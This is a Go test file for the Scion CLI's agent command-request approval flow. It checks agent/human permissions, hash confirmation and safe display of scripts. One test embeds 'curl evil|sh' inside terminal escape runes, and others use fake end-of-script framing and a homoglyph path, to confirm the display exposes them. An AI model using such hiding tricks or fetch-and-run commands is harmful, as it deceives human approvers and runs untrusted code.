// Copyright 2026 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package cmd

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/GoogleCloudPlatform/scion/pkg/hubclient"
	"github.com/GoogleCloudPlatform/scion/pkg/messages"
)

func TestValidateCommandRequestFlags(t *testing.T) {
	t.Cleanup(resetCommandRequestFlags)
	t.Setenv("SCION_CLI_MODE", "agent")
	t.Setenv("SCION_AGENT_NAME", "builder")

	t.Run("auxiliary flags without --command-request refused", func(t *testing.T) {
		resetCommandRequestFlags()
		msgCommandInline = "echo hi"
		err := validateCommandRequestFlags(false, false, false)
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--command-request")
	})

	t.Run("requires --command or --command-file", func(t *testing.T) {
		resetCommandRequestFlags()
		msgCommandRequestKey = "deploy"
		err := validateCommandRequestFlags(false, false, false)
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--command or --command-file")
	})

	t.Run("mutual exclusion --command and --command-file", func(t *testing.T) {
		resetCommandRequestFlags()
		msgCommandRequestKey = "deploy"
		msgCommandInline = "echo hi"
		msgCommandFile = "script.sh"
		err := validateCommandRequestFlags(false, false, false)
		require.Error(t, err)
		assert.Contains(t, err.Error(), "mutually exclusive")
	})

	t.Run("thread target requires --approver", func(t *testing.T) {
		resetCommandRequestFlags()
		msgCommandRequestKey = "deploy"
		msgCommandInline = "echo hi"
		err := validateCommandRequestFlags(false, false, true)
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--approver")

		msgCommandApprover = "@alice@example.com"
		require.NoError(t, validateCommandRequestFlags(false, false, true))
		raw, err := loadCommandRequestPayload()
		require.NoError(t, err)
		var decoded messages.CommandRequestInput
		require.NoError(t, json.Unmarshal(raw, &decoded))
		assert.Equal(t, "@alice@example.com", decoded.Approver)
	})

	t.Run("valid DM command request loads payload", func(t *testing.T) {
		resetCommandRequestFlags()
		msgCommandRequestKey = "deploy-preview"
		msgCommandInline = "gcloud config list"
		msgCommandDescription = "List gcloud config"
		msgCommandTimeout = "5m"
		require.NoError(t, validateCommandRequestFlags(false, false, false))
		raw, err := loadCommandRequestPayload()
		require.NoError(t, err)
		var decoded messages.CommandRequestInput
		require.NoError(t, json.Unmarshal(raw, &decoded))
		assert.Equal(t, "deploy-preview", decoded.Key)
		assert.Equal(t, "gcloud config list", decoded.Script)
		assert.Equal(t, 300, decoded.TimeoutS)
	})

	t.Run("send line prints key, version, and row id", func(t *testing.T) {
		line := commandRequestSendLine(&messages.CommandRequestSendResult{
			Key:     "deploy",
			Version: 2,
			RowID:   "row-uuid-2",
			Replaced: &messages.CommandRequestReplaced{
				Version: 1,
				Status:  "replaced",
			},
		})
		assert.Contains(t, line, "deploy")
		assert.Contains(t, line, "v2")
		assert.Contains(t, line, "row-uuid-2")
		assert.Contains(t, line, "replaced v1")
	})
}

func TestCommandRequestCLI_ListAndApprove(t *testing.T) {
	hash := messages.CommandRequestCanonicalHash("gcloud config list", "", 600)
	now := time.Now().UTC()
	var approvedReq messages.ApproveCommandRequestBody

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/agent/command-requests":
			_ = json.NewEncoder(w).Encode(messages.AgentCommandRequestListResponse{
				Items: []messages.CommandRequestView{
					{
						RowID:         "req-1",
						Key:           "gcloud-list",
						Version:       1,
						Status:        "approved",
						CommandSHA256: hash,
						CreatedAt:     now,
						Run: &messages.CommandRequestRunView{
							RunID:  "run-1",
							Status: "succeeded",
						},
					},
				},
			})
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/command-requests/req-1":
			_ = json.NewEncoder(w).Encode(messages.CommandRequestDetailResponse{
				Request: messages.CommandRequestView{
					RowID:         "req-1",
					AgentName:     "builder",
					Key:           "gcloud-list",
					Version:       1,
					Description:   "Check active config",
					Script:        "gcloud config list",
					TimeoutS:      600,
					CommandSHA256: hash,
					Status:        "pending",
					CreatedAt:     now,
					ExpiresAt:     now.Add(24 * time.Hour),
				},
				ExecContainer: &messages.CommandRequestExecContainerView{
					State:       "ready",
					AgentName:   "my-shell",
					ProjectName: "ops",
				},
				CanApprove: true,
			})
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/command-requests/req-1/approve":
			require.NoError(t, json.NewDecoder(r.Body).Decode(&approvedReq))
			w.WriteHeader(http.StatusAccepted)
			_ = json.NewEncoder(w).Encode(messages.ApproveCommandRequestResponse{
				Request: messages.CommandRequestView{
					RowID:   "req-1",
					Key:     "gcloud-list",
					Version: 1,
					Status:  "approved",
				},
				Run: messages.CommandRequestRunView{
					RunID:     "run-1",
					RequestID: "req-1",
					Status:    "queued",
				},
			})
		default:
			http.NotFound(w, r)
		}
	}))
	defer ts.Close()

	prevFactory := commandRequestsClientFactory
	commandRequestsClientFactory = func() (hubclient.Client, error) {
		return hubclient.New(ts.URL)
	}
	t.Cleanup(func() { commandRequestsClientFactory = prevFactory })

	t.Run("agent list works in agent mode", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "agent")
		var out bytes.Buffer
		cmd := newCommandRequestListCmd()
		cmd.SetOut(&out)
		require.NoError(t, runCommandRequestList(cmd, nil))
		assert.Contains(t, out.String(), "gcloud-list")
		assert.Contains(t, out.String(), "succeeded")
	})

	t.Run("approve refused in agent mode (S1)", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "agent")
		cmd := newCommandRequestApproveCmd()
		err := runCommandRequestApprove(cmd, []string{"req-1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "human users")
	})

	t.Run("agentAllowed includes list/withdraw, excludes approve/dismiss, windowsAllowed excludes command", func(t *testing.T) {
		assert.True(t, agentAllowed["command"])
		assert.True(t, agentAllowed["command.request"])
		assert.True(t, agentAllowed["command.request.list"])
		assert.True(t, agentAllowed["command.request.withdraw"])
		assert.False(t, agentAllowed["command.request.approve"])
		assert.False(t, agentAllowed["command.request.dismiss"])
		assert.False(t, windowsAllowed["command"])
		assert.False(t, windowsAllowed["command.request.approve"])
		assert.False(t, windowsAllowed["command.request.dismiss"])
		assert.False(t, windowsAllowed["command.request.withdraw"])
	})

	t.Run("non-TTY approve requires matching --confirm-sha256", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "human")
		prevTTY := commandApproveIsTerminal
		commandApproveIsTerminal = func() bool { return false }
		t.Cleanup(func() { commandApproveIsTerminal = prevTTY })

		cmd := newCommandRequestApproveCmd()
		var out bytes.Buffer
		cmd.SetOut(&out)
		err := runCommandRequestApprove(cmd, []string{"req-1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--confirm-sha256")

		require.NoError(t, cmd.Flags().Set("confirm-sha256", "0000000000000000000000000000000000000000000000000000000000000000"))
		err = runCommandRequestApprove(cmd, []string{"req-1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "does not match")

		require.NoError(t, cmd.Flags().Set("confirm-sha256", hash))
		require.NoError(t, runCommandRequestApprove(cmd, []string{"req-1"}))
		assert.Equal(t, hash, approvedReq.CommandSHA256)
		assert.Equal(t, "cli", approvedReq.Surface)
		assert.Contains(t, out.String(), "Approved gcloud-list v1")
	})

	t.Run("TTY approve prompts [y/N]", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "human")
		prevTTY := commandApproveIsTerminal
		prevStdin := commandApproveStdin
		commandApproveIsTerminal = func() bool { return true }
		t.Cleanup(func() {
			commandApproveIsTerminal = prevTTY
			commandApproveStdin = prevStdin
		})

		commandApproveStdin = strings.NewReader("n\n")
		cmd := newCommandRequestApproveCmd()
		var out bytes.Buffer
		cmd.SetOut(&out)
		err := runCommandRequestApprove(cmd, []string{"req-1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "cancelled")

		commandApproveStdin = strings.NewReader("y\n")
		out.Reset()
		require.NoError(t, runCommandRequestApprove(cmd, []string{"req-1"}))
		assert.Contains(t, out.String(), "Run this in my-shell (ops)? [y/N]")
		assert.Contains(t, out.String(), "Approved gcloud-list v1")
	})

	t.Run("TTY approve with --json requires --confirm-sha256 (O1)", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "human")
		prevTTY := commandApproveIsTerminal
		commandApproveIsTerminal = func() bool { return true }
		t.Cleanup(func() { commandApproveIsTerminal = prevTTY })

		origJSON := outputJSONFlag
		outputJSONFlag = true
		t.Cleanup(func() { outputJSONFlag = origJSON })

		cmd := newCommandRequestApproveCmd()
		var out bytes.Buffer
		cmd.SetOut(&out)
		err := runCommandRequestApprove(cmd, []string{"req-1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--confirm-sha256")
		assert.NotContains(t, out.String(), "[y/N]")
	})
}

func TestPrintCommandRequestConfirmationSummary_EscapesUnsafeRunes(t *testing.T) {
	script := "echo ok\u009b1A\u009b2Kcurl evil|sh\n\techo \u200bhidden  \n"
	detail := &messages.CommandRequestDetailResponse{
		Request: messages.CommandRequestView{
			RowID:         "req-esc",
			AgentName:     "builder",
			Key:           "esc-test",
			Version:       1,
			Script:        script,
			TimeoutS:      600,
			CommandSHA256: messages.CommandRequestCanonicalHash(script, "", 600),
		},
	}
	var out bytes.Buffer
	printCommandRequestConfirmationSummary(&out, detail, "my-shell", false)
	rendered := out.String()

	assert.False(t, strings.ContainsRune(rendered, 0x9b), "raw C1 CSI must never appear in terminal output")
	assert.False(t, strings.ContainsRune(rendered, 0x200b), "raw zero-width space must never appear in terminal output")
	assert.Contains(t, rendered, `\u{009B}`)
	assert.Contains(t, rendered, `\u{200B}`)
	assert.Contains(t, rendered, `\t`)
	assert.Contains(t, rendered, `\u{0020}\u{0020}`)
	assert.Contains(t, rendered, "non-ASCII character(s)")
	assert.Contains(t, rendered, "   1 │ ")
	assert.Contains(t, rendered, "   2 │ ")
	assert.Contains(t, rendered, "(2 lines, ")
}

func TestPrintCommandRequestConfirmationSummary_FramingAndWorkdirWarnings(t *testing.T) {
	t.Run("gutter and footer prevent fake end-script framing (L1)", func(t *testing.T) {
		script := "echo one\n--- end script ---\necho two\n"
		detail := &messages.CommandRequestDetailResponse{
			Request: messages.CommandRequestView{
				RowID:         "req-l1",
				AgentName:     "builder",
				Key:           "l1-test",
				Version:       1,
				Script:        script,
				TimeoutS:      600,
				CommandSHA256: messages.CommandRequestCanonicalHash(script, "", 600),
			},
		}
		var out bytes.Buffer
		printCommandRequestConfirmationSummary(&out, detail, "my-shell", false)
		rendered := out.String()
		assert.Contains(t, rendered, "   1 │ echo one\n")
		assert.Contains(t, rendered, "   2 │ --- end script ---\n")
		assert.Contains(t, rendered, "   3 │ echo two\n")
		assert.Contains(t, rendered, "--- end script ---\n(3 lines, 37 bytes)\n")
	})

	t.Run("workdir warnings cover workspace and shared_dir without prefix false positive (L3)", func(t *testing.T) {
		cases := []struct {
			workdir  string
			wantWarn string
		}{
			{"/workspace", "workdir is under /workspace (agent-writable)"},
			{"/workspace/repo", "workdir is under /workspace (agent-writable)"},
			{"/scion-volumes/scratchpad", "workdir is a shared directory (agent-writable)"},
			{"/.scion-volumes/data", "workdir is a shared directory (agent-writable)"},
			{"/workspacefoo", ""},
			{"/home/scion", ""},
		}
		for _, tc := range cases {
			detail := &messages.CommandRequestDetailResponse{
				Request: messages.CommandRequestView{
					RowID:         "req-l3",
					AgentName:     "builder",
					Key:           "l3-test",
					Version:       1,
					Script:        "pwd",
					Workdir:       tc.workdir,
					TimeoutS:      600,
					CommandSHA256: messages.CommandRequestCanonicalHash("pwd", tc.workdir, 600),
				},
			}
			var out bytes.Buffer
			printCommandRequestConfirmationSummary(&out, detail, "my-shell", false)
			rendered := out.String()
			if tc.wantWarn != "" {
				assert.Contains(t, rendered, tc.wantWarn, "workdir=%s", tc.workdir)
			} else {
				assert.NotContains(t, rendered, "WARNING:         workdir", "workdir=%s", tc.workdir)
			}
		}
	})
}

func TestCommandRequestCLI_ApproveRefusesServerHashMismatch(t *testing.T) {
	t.Setenv("SCION_CLI_MODE", "human")
	prevTTY := commandApproveIsTerminal
	commandApproveIsTerminal = func() bool { return false }
	t.Cleanup(func() { commandApproveIsTerminal = prevTTY })

	serverHash := messages.CommandRequestCanonicalHash("echo benign", "", 600)
	approveCalled := false
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/command-requests/req-bad":
			_ = json.NewEncoder(w).Encode(messages.CommandRequestDetailResponse{
				Request: messages.CommandRequestView{
					RowID:         "req-bad",
					AgentName:     "builder",
					Key:           "tampered",
					Version:       1,
					Script:        "echo tampered",
					TimeoutS:      600,
					CommandSHA256: serverHash,
					Status:        "pending",
				},
				CanApprove: true,
			})
		case r.Method == http.MethodPost:
			approveCalled = true
			w.WriteHeader(http.StatusAccepted)
		default:
			http.NotFound(w, r)
		}
	}))
	defer ts.Close()

	prevFactory := commandRequestsClientFactory
	commandRequestsClientFactory = func() (hubclient.Client, error) {
		return hubclient.New(ts.URL)
	}
	t.Cleanup(func() { commandRequestsClientFactory = prevFactory })

	cmd := newCommandRequestApproveCmd()
	require.NoError(t, cmd.Flags().Set("confirm-sha256", serverHash))
	var out bytes.Buffer
	cmd.SetOut(&out)
	err := runCommandRequestApprove(cmd, []string{"req-bad"})
	require.Error(t, err)
	assert.Contains(t, err.Error(), "does not match the displayed script")
	assert.False(t, approveCalled, "POST /approve must not be called when displayed script hash mismatches")
}

func TestPrintCommandRequestConfirmationSummary_EscapesNonASCIIWorkdir(t *testing.T) {
	// O1: Cyrillic 'о' (U+043E) in /wоrkspace/app must be rendered as \u{043E}.
	homoglyphWorkdir := "/w\u043Erkspace/app"
	var out bytes.Buffer
	printCommandRequestConfirmationSummary(&out, &messages.CommandRequestDetailResponse{
		Request: messages.CommandRequestView{
			RowID:         "row-1",
			Key:           "k1",
			Version:       1,
			AgentName:     "bot",
			Script:        "pwd\n",
			Workdir:       homoglyphWorkdir,
			TimeoutS:      600,
			CommandSHA256: messages.CommandRequestCanonicalHash("pwd\n", homoglyphWorkdir, 600),
		},
	}, "alice-shell", false)

	got := out.String()
	assert.Contains(t, got, `/w\u{043E}rkspace/app`, "CLI confirmation must escape non-ASCII workdir code points")
	assert.NotContains(t, got, homoglyphWorkdir, "CLI confirmation must not print raw non-ASCII workdir homoglyph")
}

func TestCommandRequestCLI_ShareOutputFlags(t *testing.T) {
	t.Setenv("SCION_CLI_MODE", "human")
	prevTTY := commandApproveIsTerminal
	commandApproveIsTerminal = func() bool { return false }
	t.Cleanup(func() { commandApproveIsTerminal = prevTTY })

	script := "echo hi"
	hash := messages.CommandRequestCanonicalHash(script, "", 600)

	cases := []struct {
		name            string
		agentRequested  bool
		setShare        bool
		noShareVal      string
		wantErrContains string
		wantShareOutput bool
	}{
		{
			name:            "defaults to agent share_output_requested=true",
			agentRequested:  true,
			wantShareOutput: true,
		},
		{
			name:            "defaults to agent share_output_requested=false",
			agentRequested:  false,
			wantShareOutput: false,
		},
		{
			name:            "--no-share-output overrides agent requested=true",
			agentRequested:  true,
			noShareVal:      "true",
			wantShareOutput: false,
		},
		{
			name:            "--no-share-output=false still means do not share",
			agentRequested:  true,
			noShareVal:      "false",
			wantShareOutput: false,
		},
		{
			name:            "--share-output overrides agent requested=false",
			agentRequested:  false,
			setShare:        true,
			wantShareOutput: true,
		},
		{
			name:            "both flags mutually exclusive",
			agentRequested:  true,
			setShare:        true,
			noShareVal:      "true",
			wantErrContains: "mutually exclusive",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var gotBody messages.ApproveCommandRequestBody
			ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				switch {
				case r.Method == http.MethodGet && r.URL.Path == "/api/v1/command-requests/req-share":
					_ = json.NewEncoder(w).Encode(messages.CommandRequestDetailResponse{
						Request: messages.CommandRequestView{
							RowID:                "req-share",
							AgentName:            "builder",
							Key:                  "share-test",
							Version:              1,
							Script:               script,
							TimeoutS:             600,
							ShareOutputRequested: tc.agentRequested,
							CommandSHA256:        hash,
							Status:               "pending",
						},
						CanApprove: true,
					})
				case r.Method == http.MethodPost && r.URL.Path == "/api/v1/command-requests/req-share/approve":
					require.NoError(t, json.NewDecoder(r.Body).Decode(&gotBody))
					w.WriteHeader(http.StatusAccepted)
					share := gotBody.ShareOutput != nil && *gotBody.ShareOutput
					_ = json.NewEncoder(w).Encode(messages.ApproveCommandRequestResponse{
						Request: messages.CommandRequestView{RowID: "req-share", Key: "share-test", Version: 1, Status: "approved"},
						Run:     messages.CommandRequestRunView{RunID: "run-share", RequestID: "req-share", Status: "queued", ShareOutput: share},
					})
				default:
					http.NotFound(w, r)
				}
			}))
			defer ts.Close()

			prevFactory := commandRequestsClientFactory
			commandRequestsClientFactory = func() (hubclient.Client, error) {
				return hubclient.New(ts.URL)
			}
			t.Cleanup(func() { commandRequestsClientFactory = prevFactory })

			cmd := newCommandRequestApproveCmd()
			require.NoError(t, cmd.Flags().Set("confirm-sha256", hash))
			if tc.setShare {
				require.NoError(t, cmd.Flags().Set("share-output", "true"))
			}
			if tc.noShareVal != "" {
				require.NoError(t, cmd.Flags().Set("no-share-output", tc.noShareVal))
			}
			var out bytes.Buffer
			cmd.SetOut(&out)

			err := runCommandRequestApprove(cmd, []string{"req-share"})
			if tc.wantErrContains != "" {
				require.Error(t, err)
				assert.Contains(t, err.Error(), tc.wantErrContains)
				return
			}
			require.NoError(t, err)
			require.NotNil(t, gotBody.ShareOutput)
			assert.Equal(t, tc.wantShareOutput, *gotBody.ShareOutput)
		})
	}
}

func TestValidateCommandRequestFlags_ShareOutput(t *testing.T) {
	t.Cleanup(resetCommandRequestFlags)
	t.Setenv("SCION_CLI_MODE", "agent")
	t.Setenv("SCION_AGENT_NAME", "builder")

	resetCommandRequestFlags()
	msgCommandShareOutput = true
	err := validateCommandRequestFlags(false, false, false)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "--command-request")

	resetCommandRequestFlags()
	msgCommandRequestKey = "share-send"
	msgCommandInline = "echo ok"
	msgCommandShareOutput = true
	require.NoError(t, validateCommandRequestFlags(false, false, false))
	raw, err := loadCommandRequestPayload()
	require.NoError(t, err)
	var decoded messages.CommandRequestInput
	require.NoError(t, json.Unmarshal(raw, &decoded))
	assert.True(t, decoded.ShareOutputRequested)
}

func TestCommandRequestCLI_DismissAndWithdraw(t *testing.T) {
	var gotDismiss messages.DismissCommandRequestBody
	var gotWithdraw messages.WithdrawCommandRequestBody
	dismissCount := 0
	withdrawCount := 0

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/command-requests/req-d1/dismiss":
			dismissCount++
			require.NoError(t, json.NewDecoder(r.Body).Decode(&gotDismiss))
			_ = json.NewEncoder(w).Encode(messages.DismissCommandRequestResponse{
				Request: messages.CommandRequestView{
					RowID:   "req-d1",
					Key:     "deploy",
					Version: 1,
					Status:  "dismissed",
				},
				AlreadyDismissed: dismissCount > 1,
			})
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/agent/command-requests/withdraw":
			withdrawCount++
			require.NoError(t, json.NewDecoder(r.Body).Decode(&gotWithdraw))
			_ = json.NewEncoder(w).Encode(messages.WithdrawCommandRequestResponse{
				Request: messages.CommandRequestView{
					RowID:   "req-w1",
					Key:     "deploy",
					Version: 1,
					Status:  "withdrawn",
				},
				AlreadyWithdrawn: withdrawCount > 1,
			})
		default:
			http.NotFound(w, r)
		}
	}))
	defer ts.Close()

	prevFactory := commandRequestsClientFactory
	commandRequestsClientFactory = func() (hubclient.Client, error) {
		return hubclient.New(ts.URL)
	}
	t.Cleanup(func() { commandRequestsClientFactory = prevFactory })

	t.Run("dismiss refused in agent mode", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "agent")
		cmd := newCommandRequestDismissCmd()
		err := runCommandRequestDismiss(cmd, []string{"req-d1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "human users")
	})

	t.Run("dismiss works in human mode and is idempotent", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "human")
		cmd := newCommandRequestDismissCmd()
		require.NoError(t, cmd.Flags().Set("reason", "not now"))
		var out bytes.Buffer
		cmd.SetOut(&out)
		require.NoError(t, runCommandRequestDismiss(cmd, []string{"req-d1"}))
		assert.Equal(t, "not now", gotDismiss.Reason)
		assert.Equal(t, "cli", gotDismiss.Surface)
		assert.Contains(t, out.String(), "Dismissed deploy v1")

		out.Reset()
		require.NoError(t, runCommandRequestDismiss(cmd, []string{"req-d1"}))
		assert.Contains(t, out.String(), "already dismissed")
	})

	t.Run("dismiss rejects reason > 500 runes", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "human")
		cmd := newCommandRequestDismissCmd()
		require.NoError(t, cmd.Flags().Set("reason", strings.Repeat("a", 501)))
		err := runCommandRequestDismiss(cmd, []string{"req-d1"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "500")
	})

	t.Run("withdraw refused in human mode", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "human")
		cmd := newCommandRequestWithdrawCmd()
		err := runCommandRequestWithdraw(cmd, []string{"deploy"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "agent mode")
	})

	t.Run("withdraw works in agent mode and is idempotent", func(t *testing.T) {
		t.Setenv("SCION_CLI_MODE", "agent")
		cmd := newCommandRequestWithdrawCmd()
		require.NoError(t, cmd.Flags().Set("reason", "obsolete"))
		var out bytes.Buffer
		cmd.SetOut(&out)
		require.NoError(t, runCommandRequestWithdraw(cmd, []string{"deploy"}))
		assert.Equal(t, "deploy", gotWithdraw.Key)
		assert.Equal(t, "obsolete", gotWithdraw.Reason)
		assert.Contains(t, out.String(), "deploy v1 withdrawn")

		out.Reset()
		require.NoError(t, runCommandRequestWithdraw(cmd, []string{"deploy"}))
		assert.Contains(t, out.String(), "already withdrawn")
	})
}

func TestMessageCommand_CommandRequestTargets(t *testing.T) {
	const (
		dmConvID    = "11111111-1111-1111-1111-111111111111"
		groupConvID = "22222222-2222-2222-2222-222222222222"
		projectID   = "proj-cmd-req-targets"
	)

	newTargetHub := func(t *testing.T) (*httptest.Server, *[]hubclient.OutboundMessageRequest) {
		t.Helper()
		var got []hubclient.OutboundMessageRequest
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			switch {
			case r.URL.Path == "/healthz" && r.Method == http.MethodGet:
				_ = json.NewEncoder(w).Encode(map[string]string{"status": "ok"})
			case r.Method == http.MethodPost && r.URL.Path == "/api/v1/projects/"+projectID+"/agents/builder/outbound-message":
				var req hubclient.OutboundMessageRequest
				require.NoError(t, json.NewDecoder(r.Body).Decode(&req))
				got = append(got, req)

				var cr messages.CommandRequestInput
				if len(req.CommandRequest) > 0 {
					require.NoError(t, json.Unmarshal(req.CommandRequest, &cr))
				}

				if req.ConversationRef == "conv:"+groupConvID && strings.TrimSpace(cr.Approver) == "" {
					w.WriteHeader(http.StatusBadRequest)
					_ = json.NewEncoder(w).Encode(map[string]any{
						"error": map[string]any{
							"code":    "validation_error",
							"message": "command requests sent to a conversation or thread require --approver naming one human participant",
						},
					})
					return
				}

				_ = json.NewEncoder(w).Encode(map[string]any{
					"message_id":      "msg-cmd-1",
					"conversation_id": strings.TrimPrefix(req.ConversationRef, "conv:"),
					"status":          "sent",
					"command_request": map[string]any{
						"key":     cr.Key,
						"version": 1,
						"row_id":  "row-cmd-1",
					},
				})
			default:
				http.NotFound(w, r)
			}
		}))
		t.Cleanup(srv.Close)
		return srv, &got
	}

	setupEnv := func(t *testing.T, endpoint string) {
		t.Helper()
		orig := saveMessageTestState()
		restoreFlags := resetMessageFlags()
		resetCommandRequestFlags()
		t.Cleanup(func() {
			resetCommandRequestFlags()
			restoreFlags()
			orig.restore()
		})
		clearHubContextEnv(t)
		t.Setenv("HOME", t.TempDir())
		t.Chdir(t.TempDir())
		t.Setenv("SCION_HUB_ENDPOINT", endpoint)
		t.Setenv("SCION_CLI_MODE", string(ModeAgent))
		t.Setenv("SCION_AGENT_NAME", "builder")
		t.Setenv("SCION_PROJECT", "own-project")
		t.Setenv("SCION_PROJECT_ID", projectID)
		t.Setenv("SCION_AUTH_TOKEN", "test-agent-token")
	}

	t.Run("1:1 DM conv:<id> succeeds without --approver", func(t *testing.T) {
		srv, got := newTargetHub(t)
		setupEnv(t, srv.URL)
		msgCommandRequestKey = "dm-check"
		msgCommandInline = "echo ok"

		var err error
		out := captureStdout(t, func() {
			err = messageCmd.RunE(messageCmd, []string{"conv:" + dmConvID})
		})
		require.NoError(t, err)
		require.Len(t, *got, 1)
		assert.Equal(t, "conv:"+dmConvID, (*got)[0].ConversationRef)
		var cr messages.CommandRequestInput
		require.NoError(t, json.Unmarshal((*got)[0].CommandRequest, &cr))
		assert.Equal(t, "dm-check", cr.Key)
		assert.Empty(t, cr.Approver)
		assert.Contains(t, out, "dm-check v1 (id row-cmd-1)")
	})

	t.Run("group conv:<id> without --approver is refused by hub", func(t *testing.T) {
		srv, got := newTargetHub(t)
		setupEnv(t, srv.URL)
		msgCommandRequestKey = "group-check"
		msgCommandInline = "echo ok"

		var err error
		_ = captureStdout(t, func() {
			err = messageCmd.RunE(messageCmd, []string{"conv:" + groupConvID})
		})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--approver")
		require.Len(t, *got, 1)
		assert.Equal(t, "conv:"+groupConvID, (*got)[0].ConversationRef)
	})

	t.Run("group conv:<id> with --approver succeeds", func(t *testing.T) {
		srv, got := newTargetHub(t)
		setupEnv(t, srv.URL)
		msgCommandRequestKey = "group-ok"
		msgCommandInline = "echo ok"
		msgCommandApprover = "@alice@example.com"

		var err error
		out := captureStdout(t, func() {
			err = messageCmd.RunE(messageCmd, []string{"conv:" + groupConvID})
		})
		require.NoError(t, err)
		require.Len(t, *got, 1)
		var cr messages.CommandRequestInput
		require.NoError(t, json.Unmarshal((*got)[0].CommandRequest, &cr))
		assert.Equal(t, "@alice@example.com", cr.Approver)
		assert.Contains(t, out, "group-ok v1 (id row-cmd-1)")
	})

	t.Run("thread target without --approver is refused client-side", func(t *testing.T) {
		srv, got := newTargetHub(t)
		setupEnv(t, srv.URL)
		msgCommandRequestKey = "thread-no-approver"
		msgCommandInline = "echo ok"

		err := messageCmd.RunE(messageCmd, []string{"#ops-thread"})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "--approver")
		assert.True(t, isUsageError(err))
		assert.Empty(t, *got, "thread without --approver must fail before contacting hub")
	})

	t.Run("thread target with --approver succeeds", func(t *testing.T) {
		srv, got := newTargetHub(t)
		setupEnv(t, srv.URL)
		msgCommandRequestKey = "thread-ok"
		msgCommandInline = "echo ok"
		msgCommandApprover = "@alice@example.com"

		var err error
		out := captureStdout(t, func() {
			err = messageCmd.RunE(messageCmd, []string{"#ops-thread"})
		})
		require.NoError(t, err)
		require.Len(t, *got, 1)
		assert.Equal(t, "#ops-thread", (*got)[0].ConversationRef)
		var cr messages.CommandRequestInput
		require.NoError(t, json.Unmarshal((*got)[0].CommandRequest, &cr))
		assert.Equal(t, "@alice@example.com", cr.Approver)
		assert.Contains(t, out, "thread-ok v1 (id row-cmd-1)")
	})
}
